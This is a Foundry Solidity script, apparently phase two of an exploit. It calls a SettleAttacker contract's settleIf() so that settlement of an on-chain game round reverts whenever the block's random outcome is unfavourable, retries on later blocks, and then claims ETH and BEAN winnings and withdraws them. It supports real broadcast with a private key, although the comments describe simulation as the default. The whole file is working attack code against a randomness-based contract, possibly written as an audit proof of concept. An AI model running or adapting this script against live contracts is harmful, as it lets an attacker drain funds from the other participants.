// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Script, console2} from "forge-std/Script.sol";
import {SettleAttacker} from "../src/SettleAttacker.sol";

/// @notice Phase 2: attempt conditional settleIf() for the given round/block. If the current
///         block's RNG outcome is unfavorable, the call reverts atomically (expected); retry
///         on a later block. After a successful settlement, claims ETH + BEAN and sweeps.
///         Default invocation is simulation; real broadcast requires --broadcast and env guards.
contract Phase2Settle is Script {
    function run() external {
        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address sender = pk != 0 ? vm.addr(pk) : vm.envOr("ATTACKER_ADDRESS", address(0xBEEF));
        address payable attacker = payable(vm.envAddress("SETTLE_ATTACKER"));
        uint64 roundId = uint64(vm.envUint("ROUND_ID"));
        uint8 wanted = uint8(vm.envOr("WANTED_BLOCK", uint256(0)));

        if (pk != 0) {
            vm.startBroadcast(pk);
        } else {
            vm.deal(sender, 1 ether);
            vm.startBroadcast(sender);
        }
        SettleAttacker(attacker).settleIf(roundId, wanted);
        SettleAttacker(attacker).claimETH();
        SettleAttacker(attacker).claimBEAN();
        SettleAttacker(attacker).withdraw();
        vm.stopBroadcast();
        console2.log("settled and claimed round", roundId);
    }
}
